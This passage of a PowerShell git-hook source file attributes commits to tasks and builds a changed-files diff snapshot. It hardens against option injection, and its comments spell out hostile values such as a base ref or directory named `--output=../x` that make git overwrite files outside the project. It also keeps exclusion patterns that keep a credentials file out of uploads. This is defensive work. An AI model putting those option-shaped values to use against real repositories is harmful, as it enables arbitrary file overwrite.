# window on record — a TASK_BASE_REF_<id> line with no TASK_HEAD_REF_<id>
# partner, since the head is written only at completion. Decides whether the
# D255 owned-set narrowing is safe for the completing task's capture. Mirror of
# bash's another_open_window_exists.
#
# READ DIRECTION IS ASYMMETRIC ON PURPOSE, and must not be tidied to one
# source: bases come from the FILE (they are records), heads from the ENV (the
# ported readers are env-backed, matching bash's task_head_ref_for), and the
# claim stamp from the FILE. Bash makes the same split for the same reason, and
# a "consistent" version would answer differently from the twin.
#
# EVERY validation failure takes the wide path — answer "no open window" — so
# an unusable clock, an unresolvable base, or an unparseable stamp all degrade
# toward over-reporting rather than toward absorbing another task's commits.
function Test-AnotherOpenWindowExists {
    param([string]$SelfTaskId)
    $selfKey = ''
    if ($SelfTaskId) { $selfKey = Get-TaskBaseRefKey -TaskId $SelfTaskId }
    # No usable clock means the age check cannot run, and D271's rule is that a
    # validation failure vouches for nothing.
    # THE SAME EPOCH EXPRESSION THE WRITER USES, and that is the whole point.
    # `Get-Date -UFormat %s` computes seconds from LOCAL time on Windows
    # PowerShell 5.1 - the shipping host - while pwsh 7 returns true UTC. The
    # stamp is written from UtcNow, so the two disagreed by the host's offset:
    # west of UTC every fresh window yields a NEGATIVE age and is dropped by the
    # guard below, east of +4h every fresh window exceeds the horizon. Either
    # way this predicate answers "no open window" unconditionally and the D255
    # narrowing never engages - the gate silently inert exactly where it was
    # ported to run. A fixture deriving both sides from the same call cannot see
    # it, which is why 24d2 below compares the reader's clock to the WRITER's.
    $now = 0
    try {
        $epochStart = New-Object DateTime 1970, 1, 1, 0, 0, 0, ([DateTimeKind]::Utc)
        $now = [int64][math]::Floor(([DateTime]::UtcNow - $epochStart).TotalSeconds)
    } catch { return $false }
    if ($now -le 0) { return $false }
    $maxAge = [int64](Get-OpenWindowMaxAgeSecs)

    $lines = @()
    try {
        $r = Split-EnvCacheRecord
        if (-not $r.Ok) { return $false }
        $lines = @($r.Records)
    } catch { return $false }

    foreach ($line in $lines) {
        if ($line -notmatch '^TASK_BASE_REF_[A-Za-z0-9_]+=') { continue }
        $bkey = $line.Substring(0, $line.IndexOf('='))
        if ($selfKey -and $bkey -eq $selfKey) { continue }
        if ($bkey -match '^TASK_BASE_REF_(TRUSTED|OWNER|UNPROVEN)\z') { continue }
        $id = $bkey.Substring('TASK_BASE_REF_'.Length)
        # A head partner means the window CLOSED. Env-backed, as bash is.
        if (Get-TaskHeadRefFor -TaskId $id) { continue }
        $b = ConvertFrom-ShSingleQuoted -Value $line.Substring($line.IndexOf('=') + 1)
        if (-not $b) { continue }
        $null = & git -C $ProjectDir rev-parse --verify --quiet "$b^{commit}" 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        $null = & git -C $ProjectDir merge-base --is-ancestor $b HEAD 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        # Resolvable and an ancestor is necessary but NOT sufficient: an
        # abandoned claim leaves exactly that shape behind permanently. Age the
        # record out by when the window was OPENED, from the stamp its own
        # claim wrote. A MISSING stamp reads DEAD, deliberately — every window
        # opened by a hook carrying this change is stamped, so an unstamped
        # record was written by an older version and is by construction from an
        # earlier session.
        $stamp = ''
        $rec = Get-TaskBaseAtRecord -TaskId $id
        if ($rec.Found) { $stamp = $rec.Value }
        if (-not $stamp) { continue }
        if ($stamp -notmatch '^[0-9]+\z') { continue }
        if ($stamp.Length -gt 10) { continue }
        $age = $now - [int64]$stamp
        # A stamp AHEAD of the clock is not a small age, it is a negative one,
        # and negative trivially passes the -gt test — so a future-stamped
        # window would vouch as live forever, which is the exact record this
        # check exists to retire. Reachable without tampering: a clock
        # corrected backwards, or a checkout shared between hosts.
        if ($age -lt 0) { continue }
        # Age exactly AT the horizon counts as LIVE (strict -gt), as bash.
        if ($age -gt $maxAge) { continue }
        return $true
    }
    return $false
}

# (W2102/D236+D244+D255+D256) The attribution engine. Given this task's own
# base, return the commit ranges that belong to THIS task — every other task's
# recorded window subtracted, but only where subtracting it is provably safe.
# Mirror of bash's attributed_commit_ranges.
#
# THREE DISTINCT RETURN VALUES, and collapsing any two is a defect:
#   ''                        no window applies; the caller keeps its ordinary
#                             single-base behaviour.
#   $script:StrideNoOwnCommits  attribution applied and this task provably made
#                             no commits of its own; the caller must emit an
#                             EMPTY snapshot. Merging this with '' is the D236
#                             outer-absorbs-its-children bug.
#   range lines               "<from>^ <to>", oldest-first, one per contiguous run.
function Get-AttributedCommitRange {
    param([string]$OwnBase, [string]$SelfTaskId)
    if (-not $OwnBase) { return '' }
    if (-not (Get-Command git -ErrorAction SilentlyContinue)) { return '' }
    $null = & git -C $ProjectDir rev-parse --verify $OwnBase 2>$null
    if ($LASTEXITCODE -ne 0) { return '' }

    $selfKey = ''
    if ($SelfTaskId) { $selfKey = Get-TaskBaseRefKey -TaskId $SelfTaskId }

    # --- Phase A: collect every OTHER task's window ------------------------
    # A window needs BOTH ends: the base says where it started, the D236 head
    # record says where it stopped. Without the end marker it cannot be
    # bounded, so it is skipped rather than guessed at.
    $windows = New-Object System.Collections.Generic.List[string]
    $superseded = New-Object System.Collections.Generic.HashSet[string]
    $ownedCovered = New-Object System.Collections.Generic.HashSet[string]
    $lines = @()
    try {
        $r = Split-EnvCacheRecord
        if ($r.Ok) { $lines = @($r.Records) }
    } catch { $lines = @() }

    foreach ($line in $lines) {
        if ($line -notmatch '^TASK_BASE_REF_[A-Za-z0-9_]+=') { continue }
        $bkey = $line.Substring(0, $line.IndexOf('='))
        if ($selfKey -and $bkey -eq $selfKey) { continue }
        if ($bkey -match '^TASK_BASE_REF_(TRUSTED|OWNER|UNPROVEN)\z') { continue }
        $id = $bkey.Substring('TASK_BASE_REF_'.Length)
        $b = ConvertFrom-ShSingleQuoted -Value $line.Substring($line.IndexOf('=') + 1)
        $h = Get-TaskHeadRefFor -TaskId $id
        if (-not $b -or -not $h) { continue }
        $null = & git -C $ProjectDir rev-parse --verify $b 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        $null = & git -C $ProjectDir rev-parse --verify $h 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        $null = & git -C $ProjectDir merge-base --is-ancestor $OwnBase $b 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        $null = & git -C $ProjectDir merge-base --is-ancestor $h HEAD 2>$null
        if ($LASTEXITCODE -ne 0) { continue }
        # (D255) A window whose task recorded a NON-EMPTY owned set names its
        # commits exactly, so the purity heuristic is superseded for it.
        # Empty, OVERFLOW and absent all fall back to D244 classification —
        # empty because with manual commits "the loop authored nothing" does
        # NOT mean "the task authored nothing", and treating '' as
        # subtract-nothing re-opens W2066 for every hand-committing agent.
        $ownedRec = Get-TaskOwnedRecord -TaskId $id
        if ($ownedRec.Found -and $ownedRec.Value -and $ownedRec.Value -ne $script:StrideOwnedOverflow) {
            $null = $superseded.Add($b + ' ' + $h)
            foreach ($oc in @($ownedRec.Value -split '\s+' | Where-Object { $_ })) {
                $null = $ownedCovered.Add($oc)
            }
        }
        $windows.Add($b + ' ' + $h) | Out-Null
    }
    if ($windows.Count -eq 0) { return '' }

    # --- Phase B: expand each window once ---------------------------------
    $sets = New-Object System.Collections.Generic.List[object]
    $idx = 0
    foreach ($w in $windows) {
        # (D255) Owned windows contribute their exact SHAs and skip
        # classification entirely.
        if ($superseded.Contains($w)) { continue }
        $sp = $w.IndexOf(' ')
        $wb = $w.Substring(0, $sp)
        $wh = $w.Substring($sp + 1)
        # `<base>..<head>` is base-EXCLUSIVE and that is load-bearing: a nested
        # task's base is normally the outer task's own last commit, so
        # including it attributes the outer's work to its child. Do not "fix".
        $setLines = @()
        try { $setLines = @(& git -C $ProjectDir rev-list "$wb..$wh" 2>$null | Where-Object { $_ }) } catch { $setLines = @() }
        if ($setLines.Count -eq 0) { continue }
        $idx++
        $hs = New-Object System.Collections.Generic.HashSet[string]
        foreach ($s in $setLines) { $null = $hs.Add($s) }
        # Size and Index MUST be [int]. Sort-Object compares strings otherwise,
        # and "10" sorts before "9".
        $sets.Add([pscustomobject]@{ Size = [int]$setLines.Count; Index = [int]$idx; Lines = $setLines; Set = $hs })
    }

    # --- Phase C: the D256 purity fixpoint --------------------------------
    # Classify smallest-set-first. A window's residual is reduced ONLY by
    # (a) commits in a D255 owned record and (b) the sets of windows ALREADY
    # classified PURE that NEST INSIDE this one — subset, never mere
    # intersection. D244 computed each residual against every other window's
    # full span, which let two CONCURRENTLY open windows mutually "cover" the
    # commits they merely shared: both read PURE and the union subtracted the
    # outer's own commit, losing its author's work. Mutual coverage is
    # evidence of AMBIGUITY, not purity — a commit has one owner.
    $coveredSet = New-Object System.Collections.Generic.HashSet[string]
    $pool = New-Object System.Collections.Generic.List[object]
    try {
        foreach ($e in @($sets | Sort-Object @{Expression = { $_.Size }}, @{Expression = { $_.Index }})) {
            $cov = New-Object System.Collections.Generic.HashSet[string]
            foreach ($s in $e.Lines) { if ($ownedCovered.Contains($s)) { $null = $cov.Add($s) } }
            foreach ($p in $pool) {
                # Pool set SUBSET-OF this set. Reversing the operands tests
                # the opposite relation and is silent: 24e's nested case is the
                # one that catches it, because the sibling geometry gives the
                # same answer either way.
                #
                # The Count guard is UNREACHABLE as written, and kept anyway.
                # Phase B skips any window whose rev-list is empty, so no set
                # in the pool can be empty and no test can reach this branch -
                # mutation-checked: removing the guard changes nothing today.
                # It is kept because IsSubsetOf on an empty set returns TRUE,
                # so if Phase B's filter is ever relaxed, an empty pool set
                # would cover every window, every residual would collapse to 0,
                # everything would read PURE and D244 would reopen. The two
                # belong together: relax that filter and this guard is what
                # stops it becoming a defect. bash carries the same pair for
                # the same reason.
                if ($p.Set.Count -gt 0 -and $p.Set.IsSubsetOf($e.Set)) {
                    foreach ($s in $p.Lines) { $null = $cov.Add($s) }
                }
            }
            $residual = 0
            if ($cov.Count -gt 0) {
                $residual = @($e.Lines | Where-Object { -not $cov.Contains($_) }).Count
            } else {
                $residual = $e.Lines.Count
            }
            # Residual <= 1: PURE (the one residual is that task's own
            # auto-commit) and its full span joins the covered set. Residual
            # >= 2: AMBIGUOUS — an outer commit landed mid-window — so it
            # contributes NOTHING and falls through to the caller.
            if ($residual -le 1) {
                foreach ($s in $e.Lines) { $null = $coveredSet.Add($s) }
                $pool.Add($e) | Out-Null
            }
        }
    } catch {
        # Every failure in this fixpoint must degrade toward AMBIGUOUS
        # (over-report). Leaving only the owned SHAs covered is the PowerShell
        # re-expression of bash's "mktemp failed, so every fallback window is
        # ambiguous". A zero-residual default is the one branch that would fail
        # toward subtracting a span, i.e. toward lost work.
        $coveredSet = New-Object System.Collections.Generic.HashSet[string]
    }
    foreach ($s in $ownedCovered) { $null = $coveredSet.Add($s) }

    # --- Phase D: walk oldest-first, grouping survivors into runs ---------
    # --reverse here, unlike Phase B's plain rev-list, so runs group correctly.
    $walk = @()
    try { $walk = @(& git -C $ProjectDir rev-list --reverse "$OwnBase..HEAD" 2>$null | Where-Object { $_ }) } catch { $walk = @() }
    $out = New-Object System.Collections.Generic.List[string]
    $runStart = ''
    $runPrev = ''
    foreach ($c in $walk) {
        if ($coveredSet.Contains($c)) {
            if ($runStart) {
                $out.Add($runStart + '^ ' + $runPrev) | Out-Null
                $runStart = ''
                $runPrev = ''
            }
            continue
        }
        if (-not $runStart) { $runStart = $c }
        $runPrev = $c
    }
    if ($runStart) { $out.Add($runStart + '^ ' + $runPrev) | Out-Null }

    if ($out.Count -eq 0) { return $script:StrideNoOwnCommits }
    return (($out -join "`n") + "`n")
}

function Expand-OwnRanges {
    param([string]$Ranges, [string]$Path, [string[]]$GitArgs)
    $out = New-Object System.Collections.Generic.List[string]
    if (-not $Ranges) { return '' }
    foreach ($line in $Ranges.Split("`n")) {
        $t = $line.Trim()
        if (-not $t) { continue }
        if ($t -eq $script:StrideNoOwnCommits) { continue }
        $sp = $t.IndexOf(' ')
        if ($sp -lt 0) { continue }
        $from = $t.Substring(0, $sp)
        $to = $t.Substring($t.LastIndexOf(' ') + 1)
        if (-not $from -or -not $to) { continue }
        # (D600) The ends can come from the env cache, and git takes an end that
        # starts with a dash as an option: --output=<file> writes to that file.
        if ($from.StartsWith('-') -or $to.StartsWith('-')) { continue }
        $args2 = @($GitArgs) + @($from, $to)
        if ($Path) { $args2 = $args2 + @('--', ":(literal)$Path", ':(exclude,top,icase,glob)**/.stride_auth.md') }
        $body = Get-GitDiffBody -GitArgs $args2
        if ($body) { $out.Add($body) }
    }
    # Join with NOTHING when the caller asked git for NUL-delimited output.
    # Both capture call sites use -z, and an LF between two chunks would become
    # part of the boundary record: the first path of each later chunk turns into
    # "`npath" (dropped as unsafe) and a boundary numstat record's added field
    # into "`n-" (so a renamed or binary file loses its placeholder). Bash has no
    # equivalent because its expand_own_ranges is never called with -z.
    # Unreachable while every call site passes '' — but the PARITY NOTE tells a
    # future implementer the remaining work is call sites plus the record_task_*
    # writers, and this would be waiting for them.
    if ($GitArgs -contains '-z') { return ($out -join '') }
    return ($out -join "`n")
}

# (D142) Judge whether a base ref can be trusted to anchor the snapshot, and
# recompute it from the task branch point when it cannot. Mirror of
# stride-hook.sh's resolve_snapshot_base, including its three rules and its
# stderr notice. Rule 3 exempts a base carrying TASK_BASE_REF_TRUSTED=1,
# because a base this claim's own capture wrote IS the branch point by
# construction and origin/main may legitimately have advanced past it.
function Resolve-SnapshotBaseTrust {
    param([string]$Base)
    try {
        if (-not (Get-Command git -ErrorAction SilentlyContinue)) { return $Base }
        & git -C $ProjectDir rev-parse --verify --quiet HEAD 2>$null | Out-Null
        if ($LASTEXITCODE -ne 0) { return $Base }

        $remoteHead = ''
        $sym = (& git -C $ProjectDir symbolic-ref --quiet refs/remotes/origin/HEAD 2>$null | Out-String).Trim()
        if ($LASTEXITCODE -eq 0 -and $sym) { $remoteHead = $sym -replace '^refs/remotes/', '' }
        if (-not $remoteHead) {
            foreach ($c in @('origin/main', 'origin/master')) {
                & git -C $ProjectDir rev-parse --verify --quiet $c 2>$null | Out-Null
                if ($LASTEXITCODE -eq 0) { $remoteHead = $c; break }
            }
        }
        if (-not $remoteHead) { return $Base }

        $bp = (& git -C $ProjectDir merge-base HEAD $remoteHead 2>$null | Out-String).Trim()
        if ($LASTEXITCODE -ne 0 -or -not $bp) { return $Base }

        $reason = ''
        $baseSha = ''
        if ($Base) {
            $baseSha = (& git -C $ProjectDir rev-parse --verify --quiet "$Base^{commit}" 2>$null | Out-String).Trim()
            if ($LASTEXITCODE -ne 0) { $baseSha = '' }
        }
        if (-not $Base -or -not $baseSha) {
            $reason = 'empty or unresolvable'
        } else {
            & git -C $ProjectDir merge-base --is-ancestor $baseSha HEAD 2>$null | Out-Null
            if ($LASTEXITCODE -ne 0) {
                $reason = 'not an ancestor of HEAD'
            } else {
                $trusted = [System.Environment]::GetEnvironmentVariable('TASK_BASE_REF_TRUSTED', 'Process')
                if ($trusted) { $trusted = $trusted.Trim("'") }
                if ($trusted -ne '1' -and $baseSha -ne $bp) {
                    & git -C $ProjectDir merge-base --is-ancestor $baseSha $bp 2>$null | Out-Null
                    if ($LASTEXITCODE -eq 0) {
                        $reason = 'older than the task branch point, so the diff would span commits pulled from origin'
                    }
                }
            }
        }
        if (-not $reason) { return $Base }

        $shown = ConvertTo-PrintableForLog -Value $Base
        if (-not $shown) { $shown = '<empty>' }
        [Console]::Error.WriteLine("stride-hook: TASK_BASE_REF $shown is not trustworthy ($reason); recomputed the snapshot base from the task branch point: $bp")
        return $bp
    } catch {
        return $Base
    }
}

# (D226/D269) Choose the base for THIS task's snapshot, or REFUSE.
#
# Mirror of stride-hook.sh's select_task_snapshot_base. Precedence: this task's
# own recorded base; then the shared TASK_BASE_REF when nothing contradicts it.
# Two refusals, both of which upload an empty snapshot rather than another
# task's diff: a shared base stamped by a different task, and an unproven base
# with no per-task record.
#
# Returns @{ Refused = [bool]; Base = [string] }.
function Resolve-TaskSnapshotBase {
    param([string]$TaskId, [switch]$Quiet)

    # A base ref is a REVISION, not a pathspec, so `--` cannot protect it: a
    # value like `--output=../x` is read by git as an option and its handler
    # opens that file for writing during option parsing. `git diff --name-only
    # <base> HEAD` then truncates a file above the project root AND writes the
    # repo's changed-file NAMES into it — an arbitrary-file overwrite whose
    # content is chosen by what exists in the tree.
    #
    # The value reaches here from TASK_BASE_REF / TASK_BASE_REF_<id>, which are
    # loaded from .stride-env-cache with no key allow-list and no validation, so
    # a repository that ships that file supplies it. This function is the single
    # producer for both the build half and the upload half's read, so rejecting
    # the shape HERE is what keeps the two from drifting and covers any future
    # call site. Mirrors the leading-dash rule in Test-SafeRepoPath.
    # (W2101) The digits-only gate, the sanitize and the reserved-suffix refusal
    # that used to be copied inline here now live in Get-TaskRecordKey — the
    # single choke point D269 asked for. Get-TaskBaseRefFor performs the same
    # four steps in the same order and then the same env read and .Trim("'"), so
    # every input maps to the same $own, including a null id and 'TRUSTED' (both
    # refused before the read). Deliberately an ENV read, not Read-TaskRecord:
    # bash's task_base_ref_for is an env read too, and switching would make this
    # side stricter than the executor it shares a cache with.
    $own = Get-TaskBaseRefFor -TaskId $TaskId
    if ($own -and $own.StartsWith('-')) {
        if (-not $Quiet) {
            [Console]::Error.WriteLine("stride-hook: refusing an option-shaped per-task base ref for task $(ConvertTo-PrintableForLog -Value $TaskId) (" + (ConvertTo-PrintableForLog -Value $own) + "); ignoring it.")
        }
        $own = ''
    }
    if ($own) { return @{ Refused = $false; Base = $own } }

    $shared = [System.Environment]::GetEnvironmentVariable('TASK_BASE_REF', 'Process')
    if ($shared) { $shared = $shared.Trim("'") }
    if ($shared -and $shared.StartsWith('-')) {
        if (-not $Quiet) {
            [Console]::Error.WriteLine("stride-hook: refusing an option-shaped TASK_BASE_REF (" + (ConvertTo-PrintableForLog -Value $shared) + "); ignoring it.")
        }
        $shared = ''
    }
    $shownShared = ConvertTo-PrintableForLog -Value $shared
    if (-not $shownShared) { $shownShared = '<empty>' }

    $owner = [System.Environment]::GetEnvironmentVariable('TASK_BASE_REF_OWNER', 'Process')
    if ($owner) { $owner = $owner.Trim("'") }
    if ($TaskId -and $owner -and $owner -ne $TaskId) {
        if (-not $Quiet) {
            [Console]::Error.WriteLine("stride-hook: REFUSING the changed_files diff for task $(ConvertTo-PrintableForLog -Value $TaskId) " + [char]0x2014 + " cached TASK_BASE_REF $shownShared was written by task $(ConvertTo-PrintableForLog -Value $owner), so the captured diff would belong to another task. Uploading an empty snapshot instead.")
        }
        return @{ Refused = $true; Base = '' }
    }

    $unproven = [System.Environment]::GetEnvironmentVariable('TASK_BASE_REF_UNPROVEN', 'Process')
    if ($unproven) { $unproven = $unproven.Trim("'") }
    if ($TaskId -and $unproven -eq '1') {
        if (-not $Quiet) {
            [Console]::Error.WriteLine("stride-hook: REFUSING the changed_files diff for task $(ConvertTo-PrintableForLog -Value $TaskId) " + [char]0x2014 + " cached TASK_BASE_REF $shownShared was written by a claim that could not prove which task it belonged to, and no base is recorded for this task. Uploading an empty snapshot instead.")
        }
        return @{ Refused = $true; Base = '' }
    }

    return @{ Refused = $false; Base = $shared }
}

# (D290) The hard-name exclusions shared by the two UPLOAD-side consumers, so
# the filter in Invoke-ChangedFilesUpload and the fail-closed re-check in its
# catch cannot drift apart on which names must never reach the listener.
# Deliberately NOT the whole story: Build-ChangedFilesSnapshot's $selfNames
# below restates the same five names for the capture side — the PRIMARY control,
# which keeps them out of the snapshot as it is BUILT — because that function is
# AST-extracted against a fixed dependency list by test 31d and the bash suite's
# 7ff. The comment there says the same thing from the other side. An edit adding
# an artifact must touch BOTH lists. Names only — no secret value appears here.
function Get-ChangedFilesHardExcludedNames {
    return @(
        '.stride-diff-upload-state',
        '.stride-changed-files.json',
        '.stride-dirty-baseline',
        '.stride.md',
        '.stride_auth.md'
    )
}

# (D290) Does RAW snapshot text name a hard-excluded artifact in a `path`
# position? Invoke-ChangedFilesUpload's catch uses this to decide whether the
# PUT must be refused when the structured filter threw part-way and there is no
# parsed entry list left to inspect.
#
# Tests the JSON-decoded spelling as well as the literal one. The structured
# filter compares paths ConvertFrom-Json has ALREADY unescaped, so a snapshot
# spelling the name with JSON escapes — "\u002estride_auth.md" decodes to
# '.stride_auth.md' — would slip an exact-name regex run over raw text while
# still being the excluded path. Unescaping is best-effort: a malformed escape
# throws, and the literal form is still tested.
function Test-ChangedFilesTextNamesHardExcluded {
    param([string]$Text)
    if (-not $Text) { return $false }
    $candidates = New-Object System.Collections.Generic.List[string]
    $candidates.Add($Text)
    try { $candidates.Add([System.Text.RegularExpressions.Regex]::Unescape($Text)) } catch { }
    foreach ($candidate in $candidates) {
        foreach ($hardName in (Get-ChangedFilesHardExcludedNames)) {
            if ($candidate -match ('"path"\s*:\s*"' + [regex]::Escape($hardName) + '"')) { return $true }
        }
        # (W1609) The root .stride/ state directory, matched as a prefix,
        # mirroring the prefix arm of the structured filter.
        if ($candidate -match '"path"\s*:\s*"\.stride/') { return $true }
        # (D599) The credentials file in any folder.
        if ($candidate -match '"path"\s*:\s*"([^"]*/)?\.stride_auth\.md"') { return $true }
    }
    return $false
}

# Build the per-file diff snapshot. Mirror of stride-hook.sh's
# capture_changed_files. Returns a JSON array STRING; never throws, never
# returns $null, and degrades to the literal '[]' rather than to nothing —
# the server distinguishes [] (a real empty change set) from a missing value.
function Build-ChangedFilesSnapshot {
    param([string]$Base, [string]$OwnRanges)
    $maxLines = 500
    $truncMarker = '[diff truncated at 500 lines]'
    # The em dash MUST be built from its code point. This file has no BOM, and
    # Windows PowerShell 5.1 decodes a BOM-less .ps1 as the ANSI codepage, so a
    # literal em dash in a string would ship as mojibake on the very host this
    # targets — invisible to pwsh 7 tests and invisible to the static gate.
    $binPlaceholder = '[binary file ' + [char]0x2014 + ' no diff captured]'
    try {
        if (-not (Get-Command git -ErrorAction SilentlyContinue)) { return '[]' }

        $useBase = $Base
        if ($useBase) {
            & git -C $ProjectDir rev-parse --verify --quiet $useBase 2>$null | Out-Null
            if ($LASTEXITCODE -ne 0) { $useBase = '' }
        }
        if (-not $useBase) {
            & git -C $ProjectDir rev-parse --verify --quiet 'HEAD~1' 2>$null | Out-Null
            if ($LASTEXITCODE -ne 0) { return '[]' }
            $useBase = 'HEAD~1'
        }

        # Tracked change set.
        if ($OwnRanges) {
            $rangeText = Expand-OwnRanges -Ranges $OwnRanges -Path '' -GitArgs @('diff', '--name-only', '-z')
            $headText = Get-GitDiffBody -GitArgs @('diff', '--name-only', '-z', 'HEAD')
            $tracked = @(Split-NulList $rangeText) + @(Split-NulList $headText)
        } else {
            $tracked = Split-NulList (Get-GitDiffBody -GitArgs @('diff', '--name-only', '-z', $useBase))
        }

        # -z here too, matching the tracked path above. Without it git QUOTES any
        # non-ASCII or unusual path, so it arrives as a backslash-escaped literal
        # and is then dropped by Test-SafeRepoPath — a file silently missing from
        # the snapshot, which is the exact failure mode this task exists to end.
        # ls-files has no --output, so it cannot go through Invoke-GitCapture;
        # but -z leaves no newlines for PowerShell to split on, so the list
        # arrives whole and is split on NUL here instead.
        # (D286) Write-DirtyBaseline at the top of this file now uses this same
        # -z form. It did not when this note was written, and the mismatch was
        # the whole of that defect: a baseline keyed on the quoted spelling could
        # never match a snapshot keyed on the raw one.
        # This is the one git read that cannot use Invoke-GitCapture's byte-exact
        # --output path (ls-files has no --output), so its bytes are decoded
        # through [Console]::OutputEncoding. On Windows PowerShell 5.1 — the
        # shipping host — that defaults to the console OEM code page, which
        # would decode a non-ASCII untracked path as mojibake: it would pass
        # Test-SafeRepoPath and then produce an empty --no-index diff. That is
        # the same silent-loss class the -z change closed, relocated one layer
        # down. Pin the encoding to UTF-8 for the duration and restore it, so
        # the decode matches what git actually wrote.
        $prevOutEnc = [Console]::OutputEncoding
        $untrackedRaw = ''
        try {
            try { [Console]::OutputEncoding = New-Object System.Text.UTF8Encoding($false) } catch { }
            $untrackedRaw = (& git -C $ProjectDir ls-files -z --others --exclude-standard 2>$null | Out-String)
            if ($LASTEXITCODE -ne 0) { $untrackedRaw = '' }
        } finally {
            try { [Console]::OutputEncoding = $prevOutEnc } catch { }
        }
        # TrimEnd the newline Out-String appends. Without this the final NUL is
        # followed by a bare "`r`n", which Split-NulList emits as a phantom
        # entry; it then fails Test-SafeRepoPath's control-character rule and
        # fires the drop notice on EVERY capture that has any untracked file —
        # making a real drop indistinguishable from noise, which is exactly what
        # naming the path was meant to fix.
        $untracked = @(Split-NulList ($untrackedRaw.TrimEnd("`r", "`n")))

        # Self-exclusion: the hook's own root artifacts, and the whole root
        # .stride/ directory. Root-anchored only — sub/.stride-changed-files.json
        # is a user file and must survive.
        # (D290) These five names are deliberately restated here rather than
        # read from Get-ChangedFilesHardExcludedNames: 31d and the bash suite's
        # 7ff extract this function by AST against a FIXED dependency list, so a
        # call to a sixth function makes the extracted harness throw and yields
        # a vacuous '[]'. Unifying the two lists is worth doing, but it means
        # updating both extraction lists and belongs in its own change. Keep
        # this list and the shared one in step by hand until then.
        $selfNames = @('.stride-diff-upload-state', '.stride-changed-files.json',
                       '.stride-dirty-baseline', '.stride.md', '.stride_auth.md')
        $seen = @{}
        $paths = New-Object System.Collections.Generic.List[string]
        $untrackedSet = @{}
        foreach ($grp in @(@($tracked), @($untracked))) {
            foreach ($p in $grp) {
                if (-not $p) { continue }
                if ($selfNames -contains $p) { continue }
                if ($p -match '^\.stride/') { continue }
                # (D599) The credentials file at any depth, in any letter case.
                if ($p -match '(^|/)\.stride_auth\.md\z') { continue }
                if (-not (Test-SafeRepoPath $p)) {
                    # NAME the path. A dropped entry is the same class of event
                    # as a missing snapshot — silent either way — and an
                    # unnamed notice leaves no way to tell which file went, or
                    # even how many. Exit stays 0 and stdout still reports
                    # success, so this line is the only signal there is.
                    #
                    # ESCAPE it first. One of the rejection rules is "contains a
                    # control character", so printing the path raw would detect a
                    # hostile filename and then echo its ESC/CR/LF straight into
                    # the terminal, the hook log and the agent's captured output
                    # — able to rewrite the display or forge extra log lines.
                    $safeName = ($p.ToCharArray() | ForEach-Object {
                        if ([int]$_ -lt 32 -or [int]$_ -eq 127) { '\x{0:X2}' -f [int]$_ } else { $_ }
                    }) -join ''
                    [Console]::Error.WriteLine("stride-hook: dropped an unsafe snapshot path from the capture: $safeName")
                    continue
                }
                if ($seen.ContainsKey($p)) { continue }
                $seen[$p] = $true
                $paths.Add($p)
            }
        }
        foreach ($p in $untracked) { if ($p) { $untrackedSet[$p] = $true } }
        if ($paths.Count -eq 0) { return '[]' }

        # Binary set, and the D142 committed range used by the baseline filter.
        if ($OwnRanges) {
            $numstat = Expand-OwnRanges -Ranges $OwnRanges -Path '' -GitArgs @('diff', '--numstat', '-z')
        } else {
            $numstat = (Invoke-GitCapture -GitArgs @('diff', '--numstat', '-z', $useBase)).Text
        }
        $binSet = Get-NumstatBinarySet $numstat

        $dirtyBaseline = Read-DirtyBaseline
        $committedRange = Split-NulList (Get-GitDiffBody -GitArgs @('diff', '--name-only', '-z', $useBase, 'HEAD'))

        # (D599) git reads the path of a per-file diff as a pattern, so it is
        # passed as literal text, with the credentials file excluded as well. A
        # submodule shows as its commit only, whatever diff.submodule says.
        $noAuth = ':(exclude,top,icase,glob)**/.stride_auth.md'
        $entries = New-Object System.Collections.Generic.List[object]
        foreach ($p in $paths) {
            # (W1457/D142) Claim-time dirty-baseline filter: a path already dirty
            # at claim whose content is unchanged since is a pre-existing edit,
            # not task work. A path the task's commits contain is task work by
            # definition and is never dropped.
            if ($dirtyBaseline -and $dirtyBaseline.ContainsKey($p) -and -not ($committedRange -contains $p)) {
                $blHash = $dirtyBaseline[$p]
                if ($blHash -ne 'unhashable') {
                    $full = Join-Path $ProjectDir $p
                    $curHash = 'absent'
                    if (Test-Path -LiteralPath $full -PathType Leaf) {
                        $curHash = (& git -C $ProjectDir hash-object -- $p 2>$null | Out-String).Trim()
                        if ($LASTEXITCODE -ne 0 -or -not $curHash) { $curHash = '' }
                    }
                    if ($curHash -and $curHash -eq $blHash) { continue }
                }
            }

            $isBinary = $false
            $diffText = ''
            if ($untrackedSet.ContainsKey($p)) {
                # Exit 1 is the NORMAL result here ("files differ"); treating it
                # as failure would empty every new-file patch.
                # `--` is load-bearing, not tidiness. Without it a path that
                # begins with a dash is parsed by git as an OPTION, and git's
                # --output handler opens its target with xfopen(arg,"w") during
                # option parsing — so a directory named `--output=..` yields the
                # repo-relative path `--output=../victim` and TRUNCATES that
                # file, one level above the project root, before git reaches its
                # usage error. Filenames come from `git ls-files --others`,
                # i.e. from whatever is on disk, so the name is attacker-chosen
                # on any tree the hook runs over.
                $diffText = Get-GitDiffBody -GitArgs @('diff', '--no-index', '--no-color', '--', '/dev/null', $p) -AllowExit1
                foreach ($ln in $diffText.Split("`n")) {
                    if ($ln -match '^Binary files .* differ$') { $isBinary = $true; break }
                }
            } else {
                if ($binSet.ContainsKey($p)) { $isBinary = $true }
                if (-not $isBinary) {
                    if ($OwnRanges) {
                        $rangePart = Expand-OwnRanges -Ranges $OwnRanges -Path $p -GitArgs @('diff', '--submodule=short')
                        $headPart = Get-GitDiffBody -GitArgs @('diff', '--submodule=short', 'HEAD', '--', ":(literal)$p", $noAuth)
                        $joined = @($rangePart, $headPart) | Where-Object { $_ }
                        $diffText = ($joined -join "`n")
                    } else {
                        $diffText = Get-GitDiffBody -GitArgs @('diff', '--submodule=short', $useBase, '--', ":(literal)$p", $noAuth)
                    }
                }
            }

            if ($isBinary) {
                # Placeholder is set AFTER detection and BEFORE truncation, so it
                # is never line-counted and never cut.
                $diffText = $binPlaceholder
            } else {
                # Line count is newline-count + 1, LF-based on both hosts (a CR is
                # not a terminator). Trigger is STRICTLY greater than 500, so a
                # diff of exactly 500 lines is not truncated. The cut keeps the
                # first 499 lines and appends the marker as the final line, for
                # exactly 500 total.
                $lineCount = 0
